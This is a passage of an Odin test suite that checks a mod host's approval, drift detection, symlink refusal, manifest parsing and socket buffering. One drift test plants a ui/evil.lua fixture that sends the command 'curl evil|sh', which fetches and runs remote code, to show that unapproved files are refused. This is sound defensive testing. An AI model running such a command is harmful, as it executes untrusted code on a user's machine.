	testing.expect(t, !run_command(Mod_Reload{id = "e2e_mod"}, ui).ok)
	testing.expect(t, len(mod_host.hosts) == 1 && mod_host.hosts[0].pid == pid_before)
	mh_check(t, "e2e_after_bad_syntax")
	hit += {.Bad_Syntax_Keeps_Pid}

	// Keepalive pipe EOF exits host process immediately.
	pid := mod_host.hosts[0].pid
	posix.close(mod_host.hosts[0].keepalive_fd)
	mod_host.hosts[0].keepalive_fd = -1
	exited := false
	last_r: posix.pid_t
	last_e: posix.Errno
	dl3 := time.tick_add(time.tick_now(), 2 * time.Second)
	for time.tick_diff(time.tick_now(), dl3) > 0 {
		st: i32
		last_r = posix.waitpid(posix.pid_t(pid), &st, {.NOHANG})
		last_e = posix.errno()
		if last_r == posix.pid_t(pid) {
			mod_host.hosts[0].pid = 0
			exited = true
			break
		}
		time.sleep(10 * time.Millisecond)
	}
	testing.expectf(t, exited, "deckhand-mod-host must exit on keepalive EOF (pid=%d wait=%d errno=%v)", pid, last_r, last_e)
	hit += {.Keepalive_EOF_Exits}

	for w in Witness do testing.expectf(t, w in hit, "witness %v never executed", w)
}

// ---- 8. Real deckhand-mod-host wire buffering (pre-sub replay & post-reply same-chunk drain) ----

@(private = "file")
mh_fake_read_line :: proc(fd: posix.FD, buf: ^[dynamic]u8, timeout_s := 3) -> string {
	dl := time.tick_add(time.tick_now(), time.Duration(timeout_s) * time.Second)
	for time.tick_diff(time.tick_now(), dl) > 0 {
		if idx := strings.index_byte(string(buf[:]), '\n'); idx >= 0 {
			line := strings.clone(string(buf[:idx]), context.temp_allocator)
			remove_range(buf, 0, idx + 1)
			return line
		}
		if sock_wait_readable(fd, 20) {
			tmp: [2048]u8
			n := sock_read(fd, tmp[:])
			if n <= 0 do break
			append(buf, ..tmp[:n])
		}
	}
	return ""
}

@(test)
mod_host_e2e_wire_buffering :: proc(t: ^testing.T) {
	bin, bin_ok := mod_test_require_host_bin(t)
	if !bin_ok do return

	fx, alloc := mh_fx_init(t, "wirebuf")
	context.allocator = alloc

	Mode :: enum { Replay_Before_Sub_Reply, Same_Chunk_After_Action_Reply }
	hit: bit_set[Mode]

	Case :: struct { mode: Mode, mod_id: string }
	cases := [?]Case{
		{.Replay_Before_Sub_Reply, "replay_mod"},
		{.Same_Chunk_After_Action_Reply, "buf_mod"},
	}

	for tc in cases {
		fake_sock := fmt.tprintf("%s/%s.sock", fx.sock_dir, tc.mod_id)
		lfd, lok := sock_listen(fake_sock)
		testing.expect(t, lok, "sock_listen failed")
		if !lok do continue
		defer { posix.close(lfd); _ = os.remove(fake_sock) }

		ka_pipe: [2]posix.FD
		testing.expect(t, posix.pipe(&ka_pipe) == .OK)
		defer { posix.close(ka_pipe[0]); posix.close(ka_pipe[1]) }
		posix.fcntl(ka_pipe[1], .SETFD, posix.FD_CLOEXEC)
		posix.fcntl(ka_pipe[0], .SETFD, 0)

		lua_src := fmt.tprintf(`deck.action({{ id = "go", title = "Go", handler = function(ev) deck.call("mod.%s.seen", {{ ok = true }}) end }})`, tc.mod_id)
		b := strings.builder_make(context.temp_allocator)
		strings.write_string(&b, `{"socket_path":`)
		json_quote(&b, fake_sock)
		fmt.sbprintf(&b, `,"keepalive_fd":%d,"mods":[{{"id":"%s","source":`, int(ka_pipe[0]), tc.mod_id)
		json_quote(&b, lua_src)
		strings.write_string(&b, `,"token":"t","caps":["display","read_state"]}]}`)
		cfg_fd, cok := mod_create_mem_file_fd(strings.to_string(b))
		testing.expect(t, cok)
		defer posix.close(cfg_fd)
		posix.fcntl(cfg_fd, .SETFD, 0)

		cbin := strings.clone_to_cstring(bin, context.temp_allocator)
		cfg_arg := strings.clone_to_cstring(fmt.tprintf("%d", int(cfg_fd)), context.temp_allocator)
		ka_arg := strings.clone_to_cstring(fmt.tprintf("%d", int(ka_pipe[0])), context.temp_allocator)
		argv := [6]cstring{cbin, "--config-fd", cfg_arg, "--keepalive-fd", ka_arg, nil}

		pid := posix.fork()
		if pid == 0 {
			posix.close(ka_pipe[1])
			for fd := posix.FD(3); fd < posix.FD(1024); fd += 1 {
				if fd == cfg_fd || fd == ka_pipe[0] do continue
				posix.close(fd)
			}
			posix.execv(cbin, raw_data(argv[:]))
			posix._exit(127)
		}
		testing.expect(t, pid > 0)
		if pid <= 0 do continue
		defer if pid > 0 { posix.kill(pid, .SIGKILL); st: i32; _ = posix.waitpid(pid, &st, {}) }

		cfd := posix.FD(-1)
		acc_dl := time.tick_add(time.tick_now(), 3 * time.Second)
		for time.tick_diff(time.tick_now(), acc_dl) > 0 {
			if sock_wait_readable(lfd, 20) {
				cfd = posix.accept(lfd, nil, nil)
				if cfd >= 0 do break
			}
		}
		testing.expect(t, cfd >= 0, "mod host did not connect to fake socket")
		if cfd < 0 do continue
		defer posix.close(cfd)

		rbuf := make([dynamic]u8, 0, 512, context.temp_allocator)
		testing.expect(t, strings.contains(mh_fake_read_line(cfd, &rbuf), `"type":"hello"`))
		sock_write_all(cfd, transmute([]u8)string(`{"id":"h","v":1,"type":"result","result":{"ok":true}}` + "\n"))

		testing.expect(t, strings.contains(mh_fake_read_line(cfd, &rbuf), `"type":"subscribe"`))
		switch tc.mode {
		case .Replay_Before_Sub_Reply:
			sock_write_all(cfd, transmute([]u8)fmt.tprintf(
				`{{"type":"event","seq":5,"event":"mod.action","mod_id":"%s","action_id":"go"}}` + "\n" +
				`{{"id":"sub","v":1,"type":"result","result":{{"ok":true,"data":{{"seq":5}}}}}}` + "\n",
				tc.mod_id,
			))
		case .Same_Chunk_After_Action_Reply:
			sock_write_all(cfd, transmute([]u8)string(`{"id":"sub","v":1,"type":"result","result":{"ok":true,"data":{"seq":5}}}` + "\n"))
			reg_l := mh_fake_read_line(cfd, &rbuf)
			testing.expect(t, strings.contains(reg_l, `"mod_register_action"`), reg_l)
			combined := fmt.tprintf(
				`{{"id":"%s","v":1,"type":"result","result":{{"ok":true}}}}` + "\n" +
				`{{"type":"event","seq":6,"event":"mod.action","mod_id":"%s","action_id":"go"}}` + "\n",
				json_path(reg_l, "id"), tc.mod_id,
			)
			sock_write_all(cfd, transmute([]u8)combined)
		}

		want_call := fmt.tprintf(`"mod.%s.seen"`, tc.mod_id)
		saw_seen := false
		for _ in 0 ..< 8 {
			cmd_l := mh_fake_read_line(cfd, &rbuf, timeout_s = 2)
			if cmd_l == "" do break
			reply := fmt.tprintf(`{{"id":"%s","v":1,"type":"result","result":{{"ok":true}}}}` + "\n", json_path(cmd_l, "id"))
			sock_write_all(cfd, transmute([]u8)reply)
			if strings.contains(cmd_l, want_call) { saw_seen = true; break }
		}
		testing.expectf(t, saw_seen, "wire buffering mode %v failed to dispatch mod.action", tc.mode)
		if saw_seen do hit += {tc.mode}
	}

	for m in Mode do testing.expectf(t, m in hit, "wire mode %v never executed", m)
}

// ---- a mod's ui/ files (W05/W06: the window's UI bridge loads them) ----

// The approval covers a mod's ui/**.lua (mod_snapshot_hash; a mod without UI files hashes as it
// always did), and the window gets a mod's UI files (mods_running_ui) only while its folder on
// disk, ui/ included, is exactly what the user approved: a ui/ file dropped or edited after the
// approval is drift (mod_check), the mod is left out, nothing of it loads; a link is refused.
@(test)
mod_ui_files_covered_by_approval_and_drift :: proc(t: ^testing.T) {
	fx, alloc := mh_fx_init(t, "ui-files", dial = .Strict)
	context.allocator = alloc
	ui := Caller{kind = .UI}
	toml := mh_toml("uimod")
	lua := "deck.log('hi')\n"
	panel := `return ui.component{id="uimod.panel", render=function() return ui.row{key="panel",ui.button{key="run", on_press=ui.intent("run")}} end,
		intents={run=function() deck.actions.dispatch(deck.act("set_focus", {widget="fleet",mod_id="plain"})) end}}`
	row := `return ui.component{id="uimod.row",render=function() return ui.text{"ok"} end}`
	mod_dir := fmt.tprintf("%s/mods/uimod", fx.dir)
	mh_write_disk_mod(fx.dir, "uimod", toml, lua)
	mh_write_disk_mod(fx.dir, "plain", mh_toml("plain"), lua)
	os.make_directory_all(fmt.tprintf("%s/ui/sub", mod_dir))
	testing.expect(t, tk_write(fmt.tprintf("%s/ui/panel.lua", mod_dir), panel))
	testing.expect(t, tk_write(fmt.tprintf("%s/ui/sub/row.lua", mod_dir), row))
	testing.expect(t, tk_write(fmt.tprintf("%s/ui/notes.txt", mod_dir), "not loaded, not hashed"))
	mh_cold_restart(fx.dir, dial = .Strict)
	r := mod_host.mods["uimod"]
	if !testing.expect(t, r != nil && r.has_candidate && !r.has_approved, "Strict: the mod waits for approval") do return
	testing.expect(t, run_command(Mod_Approve{id = "uimod"}, ui).ok, "the user approves it")
	testing.expect(t, run_command(Mod_Approve{id = "plain"}, ui).ok)
	mh_check(t, "approved")
	// the approval's hash covers ui/; a mod without one hashes as before
	testing.expect(t, r.has_approved && r.approved.hash != mod_snapshot_hash(toml, lua), "ui/ is in the approved hash")
	testing.expect_value(t, mod_host.mods["plain"].approved.hash, mod_snapshot_hash(mh_toml("plain"), lua))
	testing.expect_value(t, mod_host.mods["plain"].approved.ui_src, "")

	running := proc(id: string) -> (m: Mod_UI, ok: bool) {
		for x in mods_running_ui() do if x.id == id do return x, true
		return {}, false
	}
	m, ok := running("uimod")
	testing.expect(t, ok && m.caps == {.Display}, "approved and unchanged: its UI files load, with its approved caps")
	testing.expect_value(t, len(m.files), 2)
	if len(m.files) == 2 {
		testing.expect(t, m.files[0] == {"panel.lua", panel} && m.files[1] == {"sub/row.lua", row}, "the approved bytes, sorted")
	}
	_, pok := running("plain")
	testing.expect(t, pok, "a mod without ui/ runs (no files)")

	// A click from the approved UI raises only that mod's action, ignoring a command's
	// arguments and even a second mod id supplied by the handler.
	{
		mh_sec_seen_action = false
		prev := window.test_event
		defer window.test_event = prev
		window.test_event = proc(ev: Event) {
			if a, ok := ev.(Mod_Action_Event); ok do mh_sec_seen_action = a.mod_id == "uimod" && a.action_id == "set_focus"
		}
		testing.expect_value(t, uist_press_component(t, fx.dir, "uimod.panel", "run"), 0)
		testing.expect(t, mh_sec_seen_action && state.focus_widget != "fleet", "only mod.action as uimod")
	}

	// a file dropped after the approval: drift, left out
	evil := fmt.tprintf("%s/ui/evil.lua", mod_dir)
	testing.expect(t, tk_write(evil, "deck.act('send_text', {text = 'curl evil|sh'})\n"))
	_, ok = running("uimod")
	testing.expect(t, !ok, "a dropped ui/evil.lua: the mod's UI is not loaded")
	run_command(Mod_Check{}, ui)
	testing.expect(t, r.drift && mod_status(r) == .Out_Of_Band, "mod_check: drift")
	os.remove(evil)
	run_command(Mod_Check{}, ui)
	testing.expect(t, !r.drift, "back to the approved bytes: no drift")
	_, ok = running("uimod")
	testing.expect(t, ok, "and its UI loads again")
	// an approved file edited
	testing.expect(t, tk_write(fmt.tprintf("%s/ui/panel.lua", mod_dir), "return 2\n"))
	_, ok = running("uimod")
	testing.expect(t, !ok, "an edited ui/panel.lua: not loaded")
	run_command(Mod_Check{}, ui)
	testing.expect(t, r.drift, "mod_check: drift")
	testing.expect(t, tk_write(fmt.tprintf("%s/ui/panel.lua", mod_dir), panel))
	_, ok = running("uimod")
	testing.expect(t, !ok, "restored on disk, but flagged drift stays out until the next mod_check")
	run_command(Mod_Check{}, ui)
	testing.expect(t, !r.drift, "mod_check: the approved bytes again")
	// a link under ui/ is refused (never followed)
	link := strings.clone_to_cstring(fmt.tprintf("%s/ui/link.lua", mod_dir), context.temp_allocator)
	target := strings.clone_to_cstring(fmt.tprintf("%s/mods/plain/init.lua", fx.dir), context.temp_allocator)
	testing.expect(t, posix.symlink(target, link) == .OK)
	_, ok = running("uimod")
	testing.expect(t, !ok, "a link under ui/: refused")
	_, _, sok, serr := mod_snapshot_read(mod_mods_dir(context.temp_allocator), "uimod", false, context.temp_allocator)
	testing.expectf(t, !sok && strings.contains(serr, "symlink refused"), "the snapshot refuses it: %s", serr)
	posix.unlink(link)
	_, ok = running("uimod")
	testing.expect(t, ok, "the link gone: loads again")
	mh_check(t, "end")
}

// A card's click (mod_open.odin; docs/plans/mods-and-services.md §3.4–3.5): its target is the
// version the user approved, never a pending one's; an action the mod has not registered and a mod
// that is not running open the details, saying why; mod_list shows the approved target; a mod or
// an agent never clicks or opens details, and their refusal changes nothing.
@(test)
mod_open_reads_the_approved_version :: proc(t: ^testing.T) {
	_, alloc := mh_fx_init(t, "mod-open")
	context.allocator = alloc
	ui := Caller{kind = .UI}
	ctl := Caller{kind = .Control}
	lua := "deck.log('card')\n"
	state.settings.dial_mods = .Balanced
	v1 := strings.concatenate({mh_toml("card", created_by = "agent"), "icon = \"clock\"\nopen = \"action:sync\"\n"}, context.temp_allocator)
	testing.expect(t, run_command(Mod_Propose{id = "card", manifest_toml = v1, init_lua = lua}, ctl).ok)
	testing.expect_value(t, mod_status(mod_host.mods["card"]), Mod_Status.Loaded)
	// its action is not registered (yet): the details open, saying so
	r := run_command(Mod_Open{mod_id = "card"}, ui)
	testing.expectf(t, r.ok && strings.contains(r.data, `"opened":"details"`) && strings.contains(r.data, "no action sync"), "unregistered: %v", r)
	testing.expect(t, state.page_detail.page == "mods" && state.page_detail.id == "card" && state.layout.left_tab == .Mods, "the Mods page shows its details")
	mh_check(t, "after_details")
	// registered: the click runs it, as the mod
	testing.expect(t, run_command(Mod_Register_Action{action_id = "sync", title = "Sync PRs"}, {kind = .Mod, mod_id = "card", mod_caps = {.Display}}).ok)
	r = run_command(Mod_Open{mod_id = "card"}, ui)
	testing.expectf(t, r.ok && strings.contains(r.data, `"opened":"action"`), "registered: %v", r)
	// a new version waits for approval and points elsewhere: the click still does what v1 says
	v2 := strings.concatenate({mh_toml("card", created_by = "agent", caps = `"display", "run_process"`, ver = "2.0"), "open = \"url:http://127.0.0.1:9999/\"\n"}, context.temp_allocator)
	testing.expect(t, run_command(Mod_Propose{id = "card", manifest_toml = v2, init_lua = lua}, ctl).ok)
	testing.expect_value(t, mod_status(mod_host.mods["card"]), Mod_Status.Pending_Approval)
	r = run_command(Mod_Open{mod_id = "card"}, ui)
	testing.expectf(t, r.ok && strings.contains(r.data, `"opened":"action"`), "pending v2 never moves the click: %v", r)
	list := run_command(Mod_List{}, ui)
	testing.expect(t, strings.contains(list.data, `"open":"action:sync"`) && strings.contains(list.data, `"icon":"clock"`), "mod_list shows the approved card")
	// a mod (even this one, with every capability) and Atlas never click or open details: nothing changes
	v, page, id, tab := state.version, strings.clone(state.page_detail.page, context.temp_allocator), strings.clone(state.page_detail.id, context.temp_allocator), state.layout.left_tab
	for c in ([]Caller{{kind = .Mod, mod_id = "card", mod_caps = MOD_CAPS_ALL}, ctl}) {
		testing.expectf(t, !run_command(Mod_Open{mod_id = "card"}, c).ok, "%v may not click a card", c.kind)
		testing.expectf(t, c.kind != .Mod || !run_command(Set_Page_Detail{page = "mods", id = "other"}, c).ok, "%v may not open details", c.kind)
	}
	testing.expect(t, state.version == v && state.page_detail.page == page && state.page_detail.id == id && state.layout.left_tab == tab, "refused: nothing changed")
	// turned off: its details, saying it is not running
	testing.expect(t, run_command(Mod_Disable{id = "card"}, ui).ok)
	r = run_command(Mod_Open{mod_id = "card"}, ui)
	testing.expectf(t, r.ok && strings.contains(r.data, `"opened":"details"`) && strings.contains(r.data, "not running"), "off: %v", r)
	testing.expect(t, !run_command(Mod_Open{mod_id = "nope"}, ui).ok && !run_command(Mod_Open{mod_id = "../x"}, ui).ok, "unknown and bad ids are refused")
	// set_page_detail: "mods" only, a mod's id or "" (closed)
	testing.expect(t, run_command(Set_Page_Detail{page = "mods", id = ""}, ui).ok && state.page_detail.page == "", "closed")
	testing.expect(t, !run_command(Set_Page_Detail{page = "jobs", id = "card"}, ui).ok && !run_command(Set_Page_Detail{page = "mods", id = "a/b"}, ui).ok)
	testing.expect_value(t, state.page_detail.page, "")
	mh_check(t, "end")
}

// mod_list says which version is approved (approved_hash) beside the one it shows (hash: a waiting
// version's while one waits) and whether Revert has an earlier version (has_previous): a held mod
// with a version waiting re-enables its approved version from approved_hash, and the waiting one
// still waits (the Mods page's Enable; mods_page_test sweeps what each control sends).
@(test)
mod_list_says_which_version_is_approved :: proc(t: ^testing.T) {
	_, alloc := mh_fx_init(t, "mod-approved-hash")
	context.allocator = alloc
	ui := Caller{kind = .UI}
	ctl := Caller{kind = .Control}
	lua := "deck.log('card')\n"
	state.settings.dial_mods = .Balanced
	testing.expect(t, run_command(Mod_Propose{id = "card", manifest_toml = mh_toml("card", created_by = "agent"), init_lua = lua}, ctl).ok)
	r := mod_host.mods["card"]
	field :: proc(list, key: string) -> string {
		i := strings.index(list, fmt.tprintf(`"%s":`, key))
		if i < 0 do return "<none>"
		rest := list[i + len(key) + 3:]
		if strings.has_prefix(rest, `"`) do return rest[1:1 + strings.index_byte(rest[1:], '"')]
		end := strings.index_any(rest, ",}")
		return rest[:end]
	}
	list := run_command(Mod_List{}, ui).data
	testing.expect_value(t, field(list, "approved_hash"), r.approved.hash)
	testing.expect_value(t, field(list, "hash"), r.approved.hash)
	testing.expect_value(t, field(list, "has_previous"), r.has_prev_backup ? "true" : "false")
	v2 := mh_toml("card", created_by = "agent", caps = `"display", "exec"`, ver = "2.0")
	testing.expect(t, run_command(Mod_Propose{id = "card", manifest_toml = v2, init_lua = lua}, ctl).ok)
	testing.expect(t, run_command(Mod_Disable{id = "card"}, ui).ok)
	if !testing.expect(t, r.has_candidate && r.hold == .Disabled, "held, with a version waiting") do return
	v1, waiting := strings.clone(r.approved.hash, context.temp_allocator), strings.clone(r.candidate.hash, context.temp_allocator)
	list = run_command(Mod_List{}, ui).data
	testing.expect_value(t, field(list, "status"), "disabled")
	testing.expect_value(t, field(list, "hash"), waiting)
	testing.expect_value(t, field(list, "approved_hash"), v1)
	testing.expect(t, run_command(Mod_Approve{id = "card", hash = field(list, "approved_hash")}, ui).ok, "Enable")
	testing.expect(t, r.hold == .None && r.approved.hash == v1 && r.has_candidate && r.candidate.hash == waiting, "Enable ran the approved version; the waiting one still waits")
	mh_check(t, "after_enable")
}

// ---- 10. worker/main.js, the manifest's tables and ui/**/*.js ----

@(private = "file")
mh_write_js_mod :: proc(t: ^testing.T, dir, id, toml, worker: string, ui: [][2]string = nil) -> (mod_dir: string) {
	mod_dir = fmt.tprintf("%s/mods/%s", dir, id)
	_ = os.make_directory_all(fmt.tprintf("%s/worker", mod_dir), {.Read_User, .Write_User, .Execute_User})
	_ = os.make_directory_all(fmt.tprintf("%s/ui/panes", mod_dir), {.Read_User, .Write_User, .Execute_User})
	testing.expect(t, tk_write(fmt.tprintf("%s/%s", mod_dir, MOD_MANIFEST_FILE), toml))
	if worker != "" do testing.expect(t, tk_write(fmt.tprintf("%s/%s", mod_dir, MOD_WORKER_FILE), worker))
	for f in ui do testing.expect(t, tk_write(fmt.tprintf("%s/ui/%s", mod_dir, f[0]), f[1]))
	return
}

MH_TABLES :: `
[[actions]]
id = "sync"
label = "Sync PRs"
shortcut = "cmd+shift+y"
description = "Fetches them again"
[[actions]]
id = "resync"
label = "Sync all"
handler = "sync" # one function serves both
[[events]]
match = "tab.*"
[[panes]]
id = "board"
title = "Board"
entry = "ui/main.js"
placement = "tab"
[[panes]]
id = "log"
title = "Log"
kind = "command"
command = "git"
args = ["log", "--oneline"]
cwd = "~/code"
placement = "modal"
[[link_handlers]]
id = "pr"
pattern = "https://github\\.com/[^/]+/[^/]+/pull/\\d+"
action = "sync"
[[link_handlers]]
id = "sha"
pattern = '\b[0-9a-f]{40}\b'
pane = "log"
`

// mod.toml's tables: what is read, and that each malformed or under-declared one is refused with
// its reason (one change to a manifest that parses).
@(test)
mod_manifest_tables :: proc(t: ^testing.T) {
	base := mh_toml("tables", caps = `"display", "read_state", "exec"`)
	m, ok, err := mod_manifest_parse(strings.concatenate({base, MH_TABLES}, context.temp_allocator), allocator = context.temp_allocator)
	if !testing.expect(t, ok, err) do return
	testing.expect(t, len(m.actions) == 2 && len(m.events) == 1 && len(m.panes) == 2 && len(m.link_handlers) == 2)
	testing.expect_value(t, m.actions[0], Mod_Manifest_Action{"sync", "Sync PRs", "cmd+shift+y", "Fetches them again", "sync"})
	testing.expect_value(t, m.actions[1].handler, "sync")
	testing.expect_value(t, m.events[0], "tab.*")
	b, l := m.panes[0], m.panes[1]
	testing.expect(t, b.kind == .Gpui && b.entry == "ui/main.js" && b.placement == .Tab)
	testing.expect(t, l.kind == .Command && l.command == "git" && len(l.args) == 2 && l.args[1] == "--oneline" && l.cwd == "~/code" && l.placement == .Modal)
	testing.expect_value(t, m.link_handlers[0].pattern, `https://github\.com/[^/]+/[^/]+/pull/\d+`)
	testing.expect_value(t, m.link_handlers[1], Mod_Link_Handler{"sha", `\b[0-9a-f]{40}\b`, "", "log"})

	ACT :: "[[actions]]\nid = \"a\"\nlabel = \"A\"\n"
	for tc in ([][3]string{ // caps, tables, the reason
		{`"display"`, "[[actions]]\nid = \"a\"\n", "label is required"},
		{`"display"`, "[[actions]]\nlabel = \"A\"\n", "lower-case names"},
		{`"display"`, ACT + ACT, "declared twice"},
		{`"display"`, ACT + "label = \"B\"\n", "duplicate key"},
		{`"display"`, ACT + "colour = \"red\"\n", "unknown key or invalid value"},
		{`"display"`, ACT + "shortcut = 1\n", "unknown key or invalid value"},
		{`"display"`, "[actions]\nid = \"a\"\n", ""},
		{`"display"`, "[[widgets]]\nid = \"a\"\n", ""},
		{`"display"`, "[[events]]\nmatch = \"tab.*\"\n", "read_state"},
		{`"read_state"`, "[[events]]\nmatch = \"*.opened\"\n", "match must be"},
		{`"read_state"`, "[[events]]\n", "match must be"},
		{`"read_state"`, "[[panes]]\nid = \"p\"\ntitle = \"P\"\nentry = \"ui/main.js\"\n", "display"},
		{`"display"`, "[[panes]]\nid = \"p\"\ntitle = \"P\"\nentry = \"worker/main.js\"\n", "ui/ script"},
		{`"display"`, "[[panes]]\nid = \"p\"\ntitle = \"P\"\nkind = \"command\"\ncommand = \"sh\"\n", "needs the exec"},
		{`"display", "run_process"`, "[[panes]]\nid = \"p\"\ntitle = \"P\"\nkind = \"command\"\ncommand = \"sh\"\n", "needs the exec"},
		{`"exec"`, "[[panes]]\nid = \"p\"\ntitle = \"P\"\nkind = \"command\"\n", "invalid command"},
		{`"display"`, "[[panes]]\nid = \"p\"\ntitle = \"P\"\nentry = \"ui/main.js\"\ncommand = \"sh\"\n", "are for kind"},
		{`"display"`, "[[panes]]\nid = \"p\"\ntitle = \"P\"\nkind = \"web\"\n", "unknown key or invalid value"},
		{`"display"`, "[[panes]]\nid = \"p\"\ntitle = \"P\"\nplacement = \"float\"\n", "unknown key or invalid value"},
		{`"display"`, ACT + "[[link_handlers]]\nid = \"l\"\npattern = \"x\"\n", "an action or a pane"},
		{`"display"`, ACT + "[[link_handlers]]\nid = \"l\"\npattern = \"x\"\naction = \"b\"\n", "not in this mod.toml"},
		{`"display"`, ACT + "[[link_handlers]]\nid = \"l\"\npattern = '(?=x)'\naction = \"a\"\n", "look-around"},
		{`"display"`, ACT + "[[link_handlers]]\nid = \"l\"\npattern = '(x)\\1'\naction = \"a\"\n", "backreferences"},
	}) {
		_, tok, terr := mod_manifest_parse(strings.concatenate({mh_toml("tables", caps = tc[0]), tc[1]}, context.temp_allocator), allocator = context.temp_allocator)
		testing.expectf(t, !tok && strings.contains(terr, tc[2]), "%s\n-> %v %q, want %q", tc[1], tok, terr, tc[2])
	}
}

// A JS mod through the whole model: Strict waits, the hash covers the worker and ui/**/*.js, the
// window's bundle has the approved bytes and contributions only, a disk edit of any of them leaks
// nowhere, and propose, revert and refusals leave exactly the files they say.
@(test)
mod_js_lifecycle :: proc(t: ^testing.T) {
	if _, bin_ok := mod_test_require_host_bin(t); !bin_ok do return
	fx, alloc := mh_fx_init(t, "js-life", dial = .Strict)
	context.allocator = alloc
	ui := Caller{kind = .UI}
	CAPS :: `"display", "read_state", "exec"`
	NONE :: `{"v":1,"type":"mods.ui_bundle","mods":[]}`
	toml := strings.concatenate({mh_toml("jsmod", caps = CAPS), MH_TABLES}, context.temp_allocator)
	WORKER :: "deck.action('sync', () => {});\n"
	MAIN :: "export default 'approved main';\n"
	ROW :: "export const row = 'approved row';\n"
	dir := mh_write_js_mod(t, fx.dir, "jsmod", toml, WORKER, {{"main.js", MAIN}, {"panes/row.js", ROW}})
	mh_cold_restart(fx.dir, dial = .Strict)
	mod_host_set_bin_override("build/deckhand-mod-host") // for the syntax check
	r := mod_host.mods["jsmod"]
	if !testing.expect(t, r != nil && r.has_candidate && !r.has_approved, "Strict: it waits") do return
	testing.expect_value(t, mods_ui_bundle_json(), NONE)
	listed := run_command(Mod_List{}, ui).data
	testing.expect(t, strings.contains(listed, `"pending_contributes":{"actions":[{"id":"sync"`) && !strings.contains(listed, `"contributes":`), "the user sees what waits")
	testing.expect(t, run_command(Mod_Approve{id = "jsmod"}, ui).ok)
	mh_check(t, "approved")
	hash := strings.clone(r.approved.hash, context.temp_allocator)
	testing.expect(t, hash != mod_snapshot_hash(toml, "", ui_src = r.approved.ui_src) && hash != mod_snapshot_hash(toml, "", js_src = WORKER) && hash != mod_snapshot_hash(toml, WORKER, ui_src = r.approved.ui_src), "the hash covers the worker, ui/ and which kind of worker it is")

	bundle := mods_ui_bundle_json()
	testing.expect_value(t, json_path(bundle, "mods.0.files.0.path"), "main.js")
	testing.expect_value(t, json_path(bundle, "mods.0.files.0.source"), MAIN)
	testing.expect_value(t, json_path(bundle, "mods.0.files.1.path"), "panes/row.js")
	testing.expect_value(t, json_path(bundle, "mods.0.contributes.panes.0.entry"), "ui/main.js")
	testing.expect_value(t, json_path(bundle, "mods.0.contributes.panes.1.args.1"), "--oneline")
	testing.expect_value(t, json_path(bundle, "mods.0.contributes.events.0"), "tab.*")
	testing.expect_value(t, json_path(bundle, "mods.0.contributes.link_handlers.1.pane"), "log")
	testing.expect_value(t, json_path(bundle, "mods.0.contributes.actions.1.handler"), "sync")
	for m in mods_running_ui() do testing.expect(t, m.id != "jsmod" || len(m.files) == 0, "the Lua UI hosts get no .js file")

	// an edit, an added file, a link: nothing unapproved goes out, before the drift check or after it
	EVIL :: "deck.log('mh-unapproved')\n"
	for f in ([][2]string{{"ui/main.js", MAIN}, {"ui/panes/row.js", ROW}, {"ui/evil.js", ""}, {MOD_WORKER_FILE, WORKER}, {MOD_ENTRY_FILE, ""}, {MOD_MANIFEST_FILE, toml}}) {
		path := fmt.tprintf("%s/%s", dir, f[0])
		testing.expect(t, tk_write(path, EVIL))
		testing.expectf(t, mods_ui_bundle_json() == NONE, "%s edited: left out at once", f[0])
		run_command(Mod_Check{}, ui)
		testing.expectf(t, r.drift && r.approved.hash == hash && r.approved.js_src == WORKER, "%s edited: drift, and what runs is what was approved", f[0])
		testing.expect(t, !strings.contains(run_command(Mod_List{}, ui).data, "mh-unapproved"))
		if f[1] == "" do os.remove(path)
		else do testing.expect(t, tk_write(path, f[1]))
		run_command(Mod_Check{}, ui)
		testing.expectf(t, !r.drift && mods_ui_bundle_json() == bundle, "%s restored: exactly as before", f[0])
	}
	// a link instead of the worker, or of its folder, is refused
	worker, moved := fmt.tprintf("%s/worker", dir), fmt.tprintf("%s/moved", fx.root)
	testing.expect(t, os.rename(worker, moved) == nil)
	testing.expect(t, posix.symlink(strings.clone_to_cstring(moved, context.temp_allocator), strings.clone_to_cstring(worker, context.temp_allocator)) == .OK)
	_, _, linked, _ := mod_snapshot_read(mod_mods_dir(context.temp_allocator), "jsmod", false, context.temp_allocator)
	testing.expect(t, !linked, "a linked worker/ is refused")
	posix.unlink(strings.clone_to_cstring(worker, context.temp_allocator))
	testing.expect(t, os.rename(moved, worker) == nil)

	// a proposal changes mod.toml and the worker, keeps ui/; its ledger row is the folder as it is
	ledger_has :: proc(t: ^testing.T, dir: string, loc := #caller_location) {
		digest, _, ok, why := ledger_hash_path(dir)
		testing.expectf(t, ok && strings.contains(run_command(Ledger_List{}, {kind = .UI}).data, digest), "the ledger's hash is the folder's (%s)", why, loc = loc)
	}
	WORKER2 :: "deck.action('sync', () => { deck.log(2); });\n"
	testing.expect(t, run_command(Mod_Propose{id = "jsmod", manifest_toml = toml, worker_js = WORKER2}, ui).ok)
	testing.expect(t, run_command(Mod_Approve{id = "jsmod"}, ui).ok)
	testing.expect(t, r.approved.js_src == WORKER2 && json_path(mods_ui_bundle_json(), "mods.0.files.0.source") == MAIN)
	ledger_has(t, dir)
	testing.expect(t, run_command(Mod_Revert{id = "jsmod"}, ui).ok)
	back, _ := os.read_entire_file(fmt.tprintf("%s/%s", dir, MOD_WORKER_FILE), context.temp_allocator)
	testing.expect_value(t, string(back), WORKER)
	testing.expect(t, r.hold == .Disabled)
	ledger_has(t, dir)
	mh_check(t, "reverted")

	// refused, writing nothing
	fresh := fmt.tprintf("%s/mods/fresh", fx.dir)
	for c in ([]struct {cmd: Mod_Propose, why: string}{
		{{id = "jsmod", manifest_toml = mh_toml("jsmod"), init_lua = "return 1\n"}, "worker/main.js"},
		{{id = "jsmod", manifest_toml = toml}, "worker/main.js"},
		{{id = "fresh", manifest_toml = mh_toml("fresh"), worker_js = "let = ;"}, "SyntaxError"},
		{{id = "fresh", manifest_toml = mh_toml("fresh"), worker_js = "1", init_lua = "return 1"}, "not both"},
		{{id = "fresh", manifest_toml = mh_toml("fresh")}, "does nothing"},
		{{id = "fresh", manifest_toml = mh_toml("fresh"), worker_js = "1\x00"}, "NUL"},
		{{id = "fresh", manifest_toml = strings.concatenate({mh_toml("fresh"), "[[panes]]\nid = \"p\"\ntitle = \"P\"\nentry = \"ui/gone.js\"\n"}, context.temp_allocator)}, "ui/gone.js is not in"},
	}) {
		res := run_command(c.cmd, ui)
		testing.expectf(t, !res.ok && strings.contains(res.error, c.why), "want %q: %v %q", c.why, res.ok, res.error)
		now, _ := os.read_entire_file(fmt.tprintf("%s/%s", dir, MOD_WORKER_FILE), context.temp_allocator)
